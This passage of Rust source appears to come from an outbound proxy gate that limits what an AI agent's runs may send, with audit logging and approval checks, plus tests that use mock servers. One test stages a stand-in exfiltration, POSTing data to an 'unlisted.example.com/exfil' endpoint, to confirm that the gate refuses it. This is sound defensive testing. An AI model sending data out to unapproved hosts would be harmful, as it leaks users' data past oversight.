        .map(|(k, v)| (k.as_str(), v.as_str()))
        .collect();
    let is_send = outbound::sends(&req.method, has_body);
    let upgrade = header_pairs
        .iter()
        .any(|(k, _)| k.eq_ignore_ascii_case("upgrade"));
    let verdict = if from_page && upgrade {
        // The gate judges requests. Nothing would judge what an open WebSocket sends.
        Verdict::Unsupported
    } else {
        state
            .sends
            .verdict_request(&origin, &req.method, has_body, &path, &header_pairs)
    };
    // A maintenance build has no claim and cannot request permission to send.
    if state.held.claim.is_nil() && (verdict != Verdict::Read || state.sends.own(&origin)) {
        return refuse(client, from_page, 403, "Forbidden", "read-only build gate").await;
    }
    let size = if !is_send && verdict == Verdict::Ask {
        Some(outbound::metadata_bytes(&path, &header_pairs))
    } else {
        size
    };
    let origin_text = origin.to_string();

    let mut act = None;
    let audit_outcome = match verdict {
        Verdict::Read => None,
        Verdict::Listed => Some(Outcome::Listed),
        Verdict::Act(kind) => {
            match dispatch::prepare(client, &mut req, &origin, &path, size, kind).await? {
                dispatch::Prepared::Act(held) => act = Some(held),
                dispatch::Prepared::Unsupported => {
                    return dispatch::unsupported(client, from_page, state, &origin_text, size)
                        .await;
                }
                dispatch::Prepared::Unclear(reason) => {
                    return dispatch::refused(client, from_page, state, &origin_text, size, reason)
                        .await;
                }
            }
            None
        }
        Verdict::Unsupported => {
            return dispatch::unsupported(client, from_page, state, &origin_text, size).await;
        }
        Verdict::Ask if from_page && !state.page_sends.take(state, &origin_text) => {
            return refuse(client, true, 403, "Forbidden", "report limit").await;
        }
        Verdict::Ask => {
            let answer = state
                .core
                .ask_send(state.held, &origin_text, size, from_page, state.ask_timeout)
                .await
                .ok()
                .map(|r| r.answer);
            match answer {
                Some(Answer::Allow) => Some(Outcome::Allowed),
                Some(Answer::Refuse) | None => {
                    state.audit.record(
                        state.held.run,
                        &origin_text,
                        size,
                        Outcome::Refused,
                        Some("destination not approved"),
                    );
                    let _ = refuse(
                        client,
                        from_page,
                        403,
                        "Forbidden",
                        "outbound send refused by gate",
                    )
                    .await;
                    return Ok(());
                }
            }
        }
    };

    let own = state.sends.own(&origin);
    // A page's name was resolved and checked when it connected; a second lookup could answer another address.
    let resolved = match page {
        Some(addrs) => Ok(addrs),
        None => state.resolver.resolve(&origin, own).await,
    };
    let addrs = match resolved {
        Ok(addrs) => addrs,
        Err(why) => {
            if audit_outcome.is_some() || act.is_some() {
                state.audit.record(
                    state.held.run,
                    &origin_text,
                    size,
                    Outcome::Refused,
                    Some("destination unavailable"),
                );
            }
            let _ = write_error(client, 403, "Forbidden", &why.to_string()).await;
            return Ok(());
        }
    };

    if let Some(outcome) = audit_outcome {
        state
            .audit
            .record(state.held.run, &origin_text, size, outcome, None);
    }

    let tcp = match state.resolver.connect(&addrs).await {
        Ok(s) => s,
        Err(e) => {
            let _ = refuse(
                client,
                from_page,
                502,
                "Bad Gateway",
                &format!("connect failed: {e}"),
            )
            .await;
            return Ok(());
        }
    };

    let expect_continue = req.headers.iter().any(|(k, v)| {
        k.eq_ignore_ascii_case("expect") && v.to_ascii_lowercase().contains("100-continue")
    });
    let head = build_upstream_head(&req.method, &path, &origin, &req.headers);
    if origin.https {
        let Ok(sni) = ServerName::try_from(strip_ipv6_brackets(&origin.host).to_owned()) else {
            let _ = refuse(
                client,
                from_page,
                400,
                "Bad Request",
                "invalid TLS server name",
            )
            .await;
            return Ok(());
        };
        let mut upstream = match state.upstream_tls.connect(sni, tcp).await {
            Ok(tls) => tls,
            Err(e) => {
                let _ = refuse(
                    client,
                    from_page,
                    502,
                    "Bad Gateway",
                    &format!("upstream TLS failed: {e}"),
                )
                .await;
                return Ok(());
            }
        };
        if let Some(act) = act {
            return act
                .send(
                    client,
                    from_page,
                    &mut upstream,
                    state,
                    &head,
                    &req.body_prefix,
                )
                .await;
        }
        relay_exchange(
            client,
            &mut upstream,
            &head,
            &req.body_prefix,
            body_kind,
            expect_continue,
        )
        .await
    } else {
        let mut upstream = tcp;
        relay_exchange(
            client,
            &mut upstream,
            &head,
            &req.body_prefix,
            body_kind,
            expect_continue,
        )
        .await
    }
}

async fn connect_any(addrs: &[SocketAddr]) -> io::Result<TcpStream> {
    let mut last_err = None;
    for &addr in addrs {
        match tokio::time::timeout(CONNECT_TIMEOUT, TcpStream::connect(addr)).await {
            Ok(Ok(stream)) => {
                let _ = stream.set_nodelay(true);
                return Ok(stream);
            }
            Ok(Err(e)) => last_err = Some(e),
            Err(_) => {
                last_err = Some(io::Error::new(
                    io::ErrorKind::TimedOut,
                    "upstream connect timed out",
                ))
            }
        }
    }
    Err(last_err.unwrap_or_else(|| io::Error::other("no upstream address")))
}

fn build_upstream_head(
    method: &str,
    path: &str,
    origin: &Origin,
    headers: &[(String, String)],
) -> Vec<u8> {
    let mut out = format!("{method} {path} HTTP/1.1\r\n");
    let mut has_host = false;
    for (name, value) in headers {
        if name.eq_ignore_ascii_case("proxy-connection")
            || name.eq_ignore_ascii_case("proxy-authorization")
            || name.eq_ignore_ascii_case("connection")
        {
            continue;
        }
        if name.eq_ignore_ascii_case("host") {
            has_host = true;
        }
        out.push_str(name);
        out.push_str(": ");
        out.push_str(value);
        out.push_str("\r\n");
    }
    if !has_host {
        let default_port = if origin.https { 443 } else { 80 };
        if origin.port == default_port {
            out.push_str(&format!("Host: {}\r\n", origin.host));
        } else {
            out.push_str(&format!("Host: {}:{}\r\n", origin.host, origin.port));
        }
    }
    out.push_str("Connection: close\r\n\r\n");
    out.into_bytes()
}

async fn relay_exchange<C, U>(
    client: &mut C,
    upstream: &mut U,
    head: &[u8],
    body_prefix: &[u8],
    body_kind: BodyKind,
    expect_continue: bool,
) -> io::Result<()>
where
    C: AsyncRead + AsyncWrite + Unpin,
    U: AsyncRead + AsyncWrite + Unpin,
{
    if !expect_continue {
        upstream.write_all(head).await?;
        match body_kind {
            BodyKind::None => {}
            BodyKind::Fixed(total) => {
                let prefix_len = usize::try_from(total)
                    .unwrap_or(usize::MAX)
                    .min(body_prefix.len());
                if prefix_len > 0 {
                    upstream.write_all(&body_prefix[..prefix_len]).await?;
                }
                let remaining = total.saturating_sub(prefix_len as u64);
                if remaining > 0 {
                    let mut limited = client.take(remaining);
                    let _ = tokio::io::copy(&mut limited, upstream).await;
                }
            }
            BodyKind::Chunked => {
                let _ = forward_chunked_body(client, upstream, body_prefix).await;
            }
        }
        let _ = upstream.flush().await;
        match tokio::io::copy(upstream, client).await {
            Ok(_) => {}
            // Upstream HTTP/1.1 servers often close after `Connection: close` without TLS close_notify.
            Err(e) if e.kind() == io::ErrorKind::UnexpectedEof => {}
            Err(e) => return Err(e),
        }
        client.flush().await?;
        let _ = client.shutdown().await;
        return Ok(());
    }

    let (mut client_r, mut client_w) = tokio::io::split(client);
    let (mut upstream_r, mut upstream_w) = tokio::io::split(upstream);

    let upload = async {
        upstream_w.write_all(head).await?;
        upstream_w.flush().await?;
        match body_kind {
            BodyKind::None => {}
            BodyKind::Fixed(total) => {
                let prefix_len = usize::try_from(total)
                    .unwrap_or(usize::MAX)
                    .min(body_prefix.len());
                if prefix_len > 0 {
                    upstream_w.write_all(&body_prefix[..prefix_len]).await?;
                }
                let remaining = total.saturating_sub(prefix_len as u64);
                if remaining > 0 {
                    let mut limited = (&mut client_r).take(remaining);
                    tokio::io::copy(&mut limited, &mut upstream_w).await?;
                }
            }
            BodyKind::Chunked => {
                forward_chunked_body(&mut client_r, &mut upstream_w, body_prefix).await?;
            }
        }
        upstream_w.flush().await
    };

    let download = async {
        match tokio::io::copy(&mut upstream_r, &mut client_w).await {
            Ok(_) => {}
            Err(e) if e.kind() == io::ErrorKind::UnexpectedEof => {}
            Err(e) => return Err(e),
        }
        client_w.flush().await?;
        let _ = client_w.shutdown().await;
        Ok(())
    };
    tokio::pin!(download);

    tokio::select! {
        down = &mut download => down,
        up = upload => {
            let down = download.await;
            match (up, down) {
                (_, Ok(())) => Ok(()),
                (Ok(()), Err(e)) => Err(e),
                (Err(e), Err(_)) => Err(e),
            }
        }
    }
}

async fn forward_chunked_body<C, U>(
    client: &mut C,
    upstream: &mut U,
    prefix: &[u8],
) -> io::Result<()>
where
    C: AsyncRead + Unpin,
    U: AsyncWrite + Unpin,
{
    let mut buf = prefix.to_vec();
    let mut tmp = [0u8; 4096];
    loop {
        let line_end = loop {
            if let Some(pos) = buf.windows(2).position(|w| w == b"\r\n") {
                break pos;
            }
            let n = client.read(&mut tmp).await?;
            if n == 0 {
                return Err(io::Error::new(
                    io::ErrorKind::UnexpectedEof,
                    "truncated chunked body",
                ));
            }
            buf.extend_from_slice(&tmp[..n]);
        };
        let size_line = std::str::from_utf8(&buf[..line_end])
            .map_err(|_| io::Error::new(io::ErrorKind::InvalidData, "non-UTF8 chunk size"))?;
        let hex = size_line.split(';').next().unwrap_or("").trim();
        let chunk_size = usize::from_str_radix(hex, 16)
            .map_err(|_| io::Error::new(io::ErrorKind::InvalidData, "invalid chunk size"))?;
        let header_slice: Vec<u8> = buf.drain(..line_end + 2).collect();
        upstream.write_all(&header_slice).await?;

        if chunk_size == 0 {
            // Forward optional trailers until the terminating CRLF.
            loop {
                if let Some(pos) = buf.windows(2).position(|w| w == b"\r\n") {
                    let trailer: Vec<u8> = buf.drain(..pos + 2).collect();
                    upstream.write_all(&trailer).await?;
                    if pos == 0 {
                        return Ok(());
                    }
                    continue;
                }
                let n = client.read(&mut tmp).await?;
                if n == 0 {
                    return Ok(());
                }
                buf.extend_from_slice(&tmp[..n]);
            }
        }

        let need = chunk_size + 2;
        while buf.len() < need {
            let n = client.read(&mut tmp).await?;
            if n == 0 {
                return Err(io::Error::new(
                    io::ErrorKind::UnexpectedEof,
                    "truncated chunk payload",
                ));
            }
            buf.extend_from_slice(&tmp[..n]);
        }
        let chunk_data: Vec<u8> = buf.drain(..need).collect();
        upstream.write_all(&chunk_data).await?;
    }
}

#[cfg(test)]
mod tests {
    use std::sync::atomic::{AtomicUsize, Ordering};

    use axum::extract::{Path as AxumPath, State};
    use axum::http::StatusCode;
    use axum::routing::{get, post};
    use axum::{Json, Router};
    use lina_core::nodes::outbound::Outbound;
    use rustls::NamedGroup;
    use rustls::pki_types::pem::PemObject as _;
    use serde_json::{Value, json};
    use sha2::{Digest as _, Sha256};
    use tokio::net::TcpListener;

    use super::*;
    use crate::test_support::TempDir;

    pub(super) mod page;

    #[derive(Clone)]
    enum CoreMode {
        Allow,
        Refuse,
        Hang,
        Approval(Arc<Mutex<Option<Value>>>),
    }

    #[derive(Clone)]
    struct MockCoreState {
        mode: CoreMode,
        asked: Arc<Mutex<Vec<Value>>>,
    }

    async fn mock_core_sends(
        State(state): State<MockCoreState>,
        AxumPath(_run): AxumPath<Uuid>,
        Json(body): Json<Value>,
    ) -> (StatusCode, Json<Value>) {
        state.asked.lock().unwrap().push(body);
        match state.mode {
            CoreMode::Allow => (
                StatusCode::OK,
                Json(json!({"answer": "allow", "reason": "approved in test"})),
            ),
            CoreMode::Refuse | CoreMode::Approval(_) => (
                StatusCode::OK,
                Json(json!({"answer": "refuse", "reason": "unlisted host"})),
            ),
            CoreMode::Hang => {
                tokio::time::sleep(Duration::from_secs(10)).await;
                (
                    StatusCode::OK,
                    Json(json!({"answer": "allow", "reason": "too late"})),
                )
            }
        }
    }

    async fn mock_act(State(state): State<MockCoreState>, Json(body): Json<Value>) -> Json<Value> {
        let mut asked = state.asked.lock().unwrap();
        let args = &body["args"];
        let answer = if args["call"] == "end" {
            json!({"recorded":"done"})
        } else if let CoreMode::Approval(grant) = &state.mode
            && grant
                .lock()
                .unwrap()
                .take_if(|request| request == &body)
                .is_some()
        {
            json!({"answer":"go","key":"a".repeat(64)})
        } else {
            json!({"answer":"wait","todo":Uuid::new_v4()})
        };
        asked.push(body);
        Json(answer)
    }

    async fn start_mock_core(mode: CoreMode) -> (SocketAddr, Arc<Mutex<Vec<Value>>>) {
        let asked = Arc::new(Mutex::new(Vec::new()));
        let state = MockCoreState {
            mode,
            asked: Arc::clone(&asked),
        };
        let app = Router::new()
            .route("/api/lina/node/runs/{run}/sends", post(mock_core_sends))
            .route("/api/lina/node/runs/{run}/act", post(mock_act))
            .route("/core-endpoint", post(|| async { "core-ok" }))
            .with_state(state);
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });
        (addr, asked)
    }

    async fn start_http_target() -> (SocketAddr, Arc<AtomicUsize>) {
        let hits = Arc::new(AtomicUsize::new(0));
        let h = Arc::clone(&hits);
        let app = Router::new().route(
            "/data",
            get({
                let h = Arc::clone(&h);
                move || async move {
                    h.fetch_add(1, Ordering::SeqCst);
                    "read-ok"
                }
            })
            .post({
                let h = Arc::clone(&h);
                move |body: String| async move {
                    h.fetch_add(1, Ordering::SeqCst);
                    format!("wrote:{}", body.len())
                }
            }),
        );
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });
        (addr, hits)
    }

    async fn start_https_target(ca: &OutboundCa, host: &str) -> (SocketAddr, Arc<AtomicUsize>) {
        let hits = Arc::new(AtomicUsize::new(0));
        let h = Arc::clone(&hits);
        let leaf = ca.leaf_for(host);
        let server_cfg = Arc::new(
            ServerConfig::builder_with_provider(Arc::new(
                rustls::crypto::aws_lc_rs::default_provider(),
            ))
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_cert_resolver(Arc::new(LeafResolver(leaf))),
        );
        let acceptor = TlsAcceptor::from(server_cfg);
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            loop {
                let Ok((tcp, _)) = listener.accept().await else {
                    break;
                };
                let acc = acceptor.clone();
                let hits = Arc::clone(&h);
                tokio::spawn(async move {
                    let Ok(mut tls) = acc.accept(tcp).await else {
                        return;
                    };
                    let Ok(Some(req)) = read_request(&mut tls).await else {
                        return;
                    };
                    // Drain any fixed-length request body like a real HTTP/1.1 server so dropping
                    // the socket after responding does not trigger TCP RST on unread body bytes.
                    if let Ok((BodyKind::Fixed(total), _, _)) = inspect_body(&req.headers) {
                        let remaining = total.saturating_sub(req.body_prefix.len() as u64);
                        if remaining > 0 {
                            let mut limited = (&mut tls).take(remaining);
                            let _ = tokio::io::copy(&mut limited, &mut tokio::io::sink()).await;
                        }
                    }
                    hits.fetch_add(1, Ordering::SeqCst);
                    let body = format!("{}:{}", req.method, req.target);
                    let group = tls.get_ref().1.negotiated_key_exchange_group().unwrap();
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nX-Group: {:?}\r\nConnection: close\r\n\r\n{body}",
                        body.len(),
                        group.name()
                    );
                    let _ = tls.write_all(resp.as_bytes()).await;
                    let _ = tls.flush().await;
                    let _ = tls.shutdown().await;
                });
            }
        });
        (addr, hits)
    }

    fn client_via_proxy(proxy_url: &str, ca_pem: &str) -> reqwest::Client {
        let cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
        lina_core::http_client::builder()
            .proxy(reqwest::Proxy::all(proxy_url).unwrap())
            .add_root_certificate(cert)
            .build()
            .unwrap()
    }

    fn read_audit_lines(path: &Path) -> Vec<Value> {
        let Ok(text) = fs::read_to_string(path) else {
            return Vec::new();
        };
        text.lines()
            .filter(|l| !l.trim().is_empty())
            .map(|l| serde_json::from_str(l).unwrap())
            .collect()
    }

    #[tokio::test]
    async fn prebuild_fetches_the_sheetjs_tarball_but_refuses_uploads() {
        let temp = TempDir::new("build-read");
        let (core, asked) = start_mock_core(CoreMode::Allow).await;
        let url = format!("http://{core}");
        let ca = OutboundCa::generate();
        let (target, hits) = start_https_target(&ca, "cdn.sheetjs.com").await;
        let gate = OutboundGate::start_with(
            Held {
                run: Uuid::new_v4(),
                claim: Uuid::nil(),
            },
            build_reads(&url).unwrap(),
            Core::new(&url, "token".into()).unwrap(),
            temp.path().join("ca.pem"),
            temp.path().join(AUDIT_LOG_FILE),
            false,
            Duration::from_secs(2),
            build_upstream_tls(Some(ca.ca_der())).unwrap(),
            Resolver::Static(Arc::new(HashMap::from([(
                ("cdn.sheetjs.com".into(), 443),
                target,
            )]))),
        )
        .await
        .unwrap();
        let client = client_via_proxy(
            &gate.proxy_url().unwrap(),
            &fs::read_to_string(gate.ca_path()).unwrap(),
        );
        let tarball = "https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz";
        let download = client
            .get(tarball)
            .header("npm-command", "ci")
            .header("pacote-req-type", "tarball")
            .send()
            .await
            .unwrap();
        assert_eq!(download.status(), StatusCode::OK);
        let upload = client.post(tarball).body("upload").send().await.unwrap();
        assert_eq!(upload.status(), StatusCode::FORBIDDEN);
        assert_eq!(hits.load(Ordering::SeqCst), 1);
        assert!(asked.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn both_tls_legs_are_post_quantum_and_the_worker_sees_the_ca_it_pins() {
        let temp = TempDir::new("outbound-hybrid");
        let (core, _) = start_mock_core(CoreMode::Allow).await;
        let url = format!("http://{core}");
        let upstream_ca = OutboundCa::generate();
        let (target, _) = start_https_target(&upstream_ca, "read.example").await;
        let gate = OutboundGate::start_with(
            Held {
                run: Uuid::new_v4(),
                claim: Uuid::nil(),
            },
            build_reads(&url).unwrap(),
            Core::new(&url, "token".into()).unwrap(),
            temp.path().join("ca.pem"),
            temp.path().join(AUDIT_LOG_FILE),
            false,
            Duration::from_secs(2),
            build_upstream_tls(Some(upstream_ca.ca_der())).unwrap(),
            Resolver::Static(Arc::new(HashMap::from([(
                ("read.example".into(), 443),
                target,
            )]))),
        )
        .await
        .unwrap();

        let pinned = CertificateDer::from_pem_file(gate.ca_path()).unwrap();
        let mut tcp = TcpStream::connect(("127.0.0.1", gate.proxy_port().unwrap()))
            .await
            .unwrap();
        tcp.write_all(b"CONNECT read.example:443 HTTP/1.1\r\n\r\n")
            .await
            .unwrap();
        let mut established = [0u8; b"HTTP/1.1 200 Connection Established\r\n\r\n".len()];
        tcp.read_exact(&mut established).await.unwrap();
        let mut tls = build_upstream_tls(Some(&pinned))
            .unwrap()
            .connect(ServerName::try_from("read.example").unwrap(), tcp)
            .await
            .unwrap();
        let (_, session) = tls.get_ref();
        assert_eq!(
            session.negotiated_key_exchange_group().unwrap().name(),
            NamedGroup::X25519MLKEM768
        );
        assert_eq!(
            Sha256::digest(&session.peer_certificates().unwrap()[1]),
            Sha256::digest(&pinned)
        );

        tls.write_all(b"GET /data HTTP/1.1\r\nHost: read.example\r\n\r\n")
            .await
            .unwrap();
        let mut reply = Vec::new();
        // The gate ends a relayed exchange without close_notify, which reads as an unexpected end.
        let _ = tls.read_to_end(&mut reply).await;
        let reply = String::from_utf8(reply).unwrap();
        assert!(reply.contains("X-Group: X25519MLKEM768\r\n"), "{reply}");
        assert!(reply.ends_with("GET:/data"), "{reply}");
    }

    #[tokio::test]
    async fn reads_pass_and_listed_sends_go_only_to_core_model_and_declared_hosts() {
        let temp = TempDir::new("outbound-listed");
        let grant = Arc::new(Mutex::new(None));
        let (core_addr, core_asked) = start_mock_core(CoreMode::Approval(grant.clone())).await;
        let (model_addr, model_hits) = start_http_target().await;
        let upstream_ca = OutboundCa::generate();
        let (declared_addr, declared_hits) =
            start_https_target(&upstream_ca, "rental.example").await;
        let (other_addr, other_hits) = start_https_target(&upstream_ca, "other.example.com").await;

        let core_url = format!("http://{core_addr}");
        let model_url = format!("http://{model_addr}");
        let sends = Sends::new(
            &core_url,
            &Outbound {
                model: Some(model_url.clone()),
                files: None,
                hosts: vec!["rental.example".to_owned()],
                writes: None,
            },
        )
        .unwrap();

        let mut map = HashMap::new();
        map.insert((core_addr.ip().to_string(), core_addr.port()), core_addr);
        map.insert((model_addr.ip().to_string(), model_addr.port()), model_addr);
        map.insert(("rental.example".to_owned(), 443), declared_addr);
        map.insert(("other.example.com".to_owned(), 443), other_addr);

        let held = Held {
            run: Uuid::new_v4(),
            claim: Uuid::new_v4(),
        };
        let ca_path = temp.path().join("outbound-ca.pem");
        let audit_path = temp.path().join(AUDIT_LOG_FILE);
        let gate = OutboundGate::start_with(
            held,
            sends,
            Core::new(&core_url, "node-token".to_owned()).unwrap(),
            ca_path.clone(),
            audit_path.clone(),
            false,
            Duration::from_secs(2),
            build_upstream_tls(Some(upstream_ca.ca_der())).unwrap(),
            Resolver::Static(Arc::new(map)),
        )
        .await
        .unwrap();

        let ca_pem = fs::read_to_string(&ca_path).unwrap();
        let client = client_via_proxy(&gate.proxy_url().unwrap(), &ca_pem);

        // 1. Read (GET without body) to an unlisted host passes and writes no audit line.
        let resp = client
            .get("https://other.example.com/docs")
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(resp.text().await.unwrap(), "GET:/docs");
        assert_eq!(other_hits.load(Ordering::SeqCst), 1);
        assert!(read_audit_lines(&audit_path).is_empty());
        assert!(core_asked.lock().unwrap().is_empty());

        // 2. Send to core passes and logs `listed`.
        let resp = client
            .post(format!("{core_url}/core-endpoint"))
            .body("hello-core")
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(resp.text().await.unwrap(), "core-ok");

        // 3. Send to model gateway passes and logs `listed`.
        let resp = client
            .post(format!("{model_url}/data"))
            .body("prompt")
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(model_hits.load(Ordering::SeqCst), 1);

        // 4. Send to kit-declared host (HTTPS 443) passes and logs `listed`.
        let resp = client
            .post("https://rental.example/upload")
            .body("payload-bytes")
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(declared_hits.load(Ordering::SeqCst), 1);

        let lines = read_audit_lines(&audit_path);
        assert_eq!(lines.len(), 3);
        assert_eq!(lines[0]["run"], json!(held.run));
        assert_eq!(lines[0]["host"], json!(format!("http://{core_addr}")));
        assert_eq!(lines[0]["size"], json!(10));
        assert_eq!(lines[0]["outcome"], json!("listed"));

        assert_eq!(lines[1]["host"], json!(format!("http://{model_addr}")));
        assert_eq!(lines[1]["size"], json!(6));
        assert_eq!(lines[1]["outcome"], json!("listed"));

        assert_eq!(lines[2]["host"], json!("https://rental.example:443"));
        assert_eq!(lines[2]["size"], json!(13));
        assert_eq!(lines[2]["outcome"], json!("listed"));
        assert!(core_asked.lock().unwrap().is_empty());

        // A kit's upload permission alone cannot approve sending a message (lina#572).
        let before = declared_hits.load(Ordering::SeqCst);
        let message = || {
            client
                .post("https://rental.example/messages")
                .body(r#"{"to":"sales","text":"Please reserve the chairs."}"#)
                .send()
        };
        let response = message().await.unwrap();
        assert_eq!(
            declared_hits.load(Ordering::SeqCst) - before,
            0,
            "unapproved messages received, status {}, core requests {}",
            response.status(),
            core_asked.lock().unwrap().len()
        );
        assert_eq!(response.status(), StatusCode::FORBIDDEN);
        let line = &read_audit_lines(&audit_path)[3];
        assert_eq!(line["outcome"], "refused");
        assert!(line["reason"].as_str().is_some_and(|s| !s.is_empty()));
        let request = core_asked.lock().unwrap()[0].clone();
        assert_eq!(request["claim"], json!(held.claim));
        assert_eq!(request["args"]["kind"], "message_send");
        assert_eq!(request["args"]["content"]["body"]["to"], "sales");
        assert_eq!(message().await.unwrap().status(), StatusCode::FORBIDDEN);
        *grant.lock().unwrap() = Some(request);
        let changed = client
            .post("https://rental.example/messages")
            .bearer_auth("synthetic-other-account")
            .body(r#"{"to":"sales","text":"Please reserve the chairs."}"#)
            .send()
            .await
            .unwrap();
        assert_eq!(changed.status(), StatusCode::FORBIDDEN);
        assert!(
            !core_asked
                .lock()
                .unwrap()
                .last()
                .unwrap()
                .to_string()
                .contains("synthetic-other-account")
        );
        assert_eq!(message().await.unwrap().status(), StatusCode::OK);
        assert_eq!(message().await.unwrap().status(), StatusCode::FORBIDDEN);
        for (path, kind) in [("mail", "mail_send"), ("orders", "order_place")] {
            let response = client
                .post(format!("https://rental.example/{path}"))
                .body(r#"{"to":"sales","amount_micros":20}"#)
                .send()
                .await
                .unwrap();
            assert_eq!(response.status(), StatusCode::FORBIDDEN);
            assert_eq!(
                core_asked.lock().unwrap().last().unwrap()["args"]["kind"],
                kind
            );
        }
        // An attachment given by reference asks the person nothing: the approval could not cover the file.
        let asked = core_asked.lock().unwrap().len();
        let response = client
            .post("https://rental.example/messages")
            .body(r#"{"to":"sales","attachments":[{"name":"guide.pdf","url":"https://files.example/guide.pdf"}]}"#)
            .send()
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::FORBIDDEN);
        assert_eq!(core_asked.lock().unwrap().len(), asked);
        let response = client
            .delete("https://rental.example/upload")
            .send()
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::FORBIDDEN);
        assert_eq!(declared_hits.load(Ordering::SeqCst) - before, 1);
    }

    #[tokio::test]
    async fn unlisted_send_asks_core_waits_and_refuses_when_denied_or_unanswered() {
        for (mode, expected_status, expected_hits, expected_outcome) in [
            (CoreMode::Allow, StatusCode::OK, 1usize, "allowed"),
            (CoreMode::Refuse, StatusCode::FORBIDDEN, 0usize, "refused"),
            (CoreMode::Hang, StatusCode::FORBIDDEN, 0usize, "refused"),
        ] {
            let temp = TempDir::new("outbound-ask");
            let (core_addr, core_asked) = start_mock_core(mode).await;
            let upstream_ca = OutboundCa::generate();
            let (other_addr, other_hits) =
                start_https_target(&upstream_ca, "unlisted.example.com").await;

            let core_url = format!("http://{core_addr}");
            let sends = Sends::new(&core_url, &Outbound::default()).unwrap();
            let mut map = HashMap::new();
            map.insert(("unlisted.example.com".to_owned(), 443), other_addr);

            let held = Held {
                run: Uuid::new_v4(),
                claim: Uuid::new_v4(),
            };
            let ca_path = temp.path().join("outbound-ca.pem");
            let audit_path = temp.path().join(AUDIT_LOG_FILE);
            let gate = OutboundGate::start_with(
                held,
                sends,
                Core::new(&core_url, "node-token".to_owned()).unwrap(),
                ca_path.clone(),
                audit_path.clone(),
                false,
                Duration::from_millis(250),
                build_upstream_tls(Some(upstream_ca.ca_der())).unwrap(),
                Resolver::Static(Arc::new(map)),
            )
            .await
            .unwrap();

            let ca_pem = fs::read_to_string(&ca_path).unwrap();
            let client = client_via_proxy(&gate.proxy_url().unwrap(), &ca_pem);
            let resp = client
                .post("https://unlisted.example.com/exfil")
                .body("1234567")
                .send()
                .await
                .unwrap();
            assert_eq!(resp.status(), expected_status);
            assert_eq!(other_hits.load(Ordering::SeqCst), expected_hits);

            let asked = core_asked.lock().unwrap();
            assert_eq!(asked.len(), 1);
            assert_eq!(
                asked[0],
                json!({"host": "https://unlisted.example.com:443", "size": 7})
            );

            let lines = read_audit_lines(&audit_path);
            assert_eq!(lines.len(), 1);
            assert_eq!(lines[0]["run"], json!(held.run));
            assert_eq!(lines[0]["host"], json!("https://unlisted.example.com:443"));
            assert_eq!(lines[0]["size"], json!(7));
            assert_eq!(lines[0]["outcome"], json!(expected_outcome));
        }
    }

    #[tokio::test]
    async fn unix_socket_gate_enforces_same_rules_for_container_slots() {
        let temp = TempDir::new("outbound-unix");
        let (core_addr, _) = start_mock_core(CoreMode::Refuse).await;
        let (target_addr, hits) = start_http_target().await;
        let core_url = format!("http://{core_addr}");
        let sends = Sends::new(&core_url, &Outbound::default()).unwrap();
        let mut map = HashMap::new();
        map.insert(("read.example.com".to_owned(), 80), target_addr);
        map.insert(("write.example.com".to_owned(), 80), target_addr);

        let held = Held {
            run: Uuid::new_v4(),
            claim: Uuid::new_v4(),
        };
        let ca_path = temp.path().join("outbound-ca.pem");
        let audit_path = temp.path().join(AUDIT_LOG_FILE);
        let gate = OutboundGate::start_with(
            held,
            sends,
            Core::new(&core_url, "node-token".to_owned()).unwrap(),
            ca_path,
            audit_path.clone(),
            true,
            Duration::from_secs(2),
            build_upstream_tls(None).unwrap(),
            Resolver::Static(Arc::new(map)),
        )
        .await
        .unwrap();
        let sock = gate.socket_path().unwrap().to_path_buf();

        // Send a raw HTTP proxy GET over the Unix socket (passes).
        let mut s = tokio::net::UnixStream::connect(&sock).await.unwrap();
        s.write_all(b"GET http://read.example.com/data HTTP/1.1\r\nHost: read.example.com\r\n\r\n")
            .await
            .unwrap();
        let mut out = String::new();
        s.read_to_string(&mut out).await.unwrap();
        assert!(out.starts_with("HTTP/1.1 200"), "{out}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);

        // Send a raw HTTP proxy POST to an unlisted host over the Unix socket (refused).
        let mut s = tokio::net::UnixStream::connect(&sock).await.unwrap();
        s.write_all(
            b"POST http://write.example.com/data HTTP/1.1\r\nHost: write.example.com\r\nContent-Length: 4\r\n\r\ntest",
        )
        .await
        .unwrap();
        let mut out = String::new();
        s.read_to_string(&mut out).await.unwrap();
        assert!(out.starts_with("HTTP/1.1 403"), "{out}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);

        let lines = read_audit_lines(&audit_path);
        assert_eq!(lines.len(), 1);
        assert_eq!(lines[0]["outcome"], json!("refused"));
        assert_eq!(lines[0]["size"], json!(4));
    }

    #[tokio::test]
    async fn expect_100_continue_relays_interim_response_before_body_upload() {
        let temp = TempDir::new("outbound-100");
        let (core_addr, _) = start_mock_core(CoreMode::Refuse).await;
        let core_url = format!("http://{core_addr}");
        let sends = Sends::new(
            &core_url,
            &Outbound {
                model: Some("http://upload.example.com".to_owned()),
                files: None,
                hosts: Vec::new(),
                writes: None,
            },
        )
        .unwrap();

        // Upstream waits for headers with Expect: 100-continue, sends 100 Continue,
        // then reads the body and returns 200 OK.
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let target_addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            let Ok((mut stream, _)) = listener.accept().await else {
                return;
            };
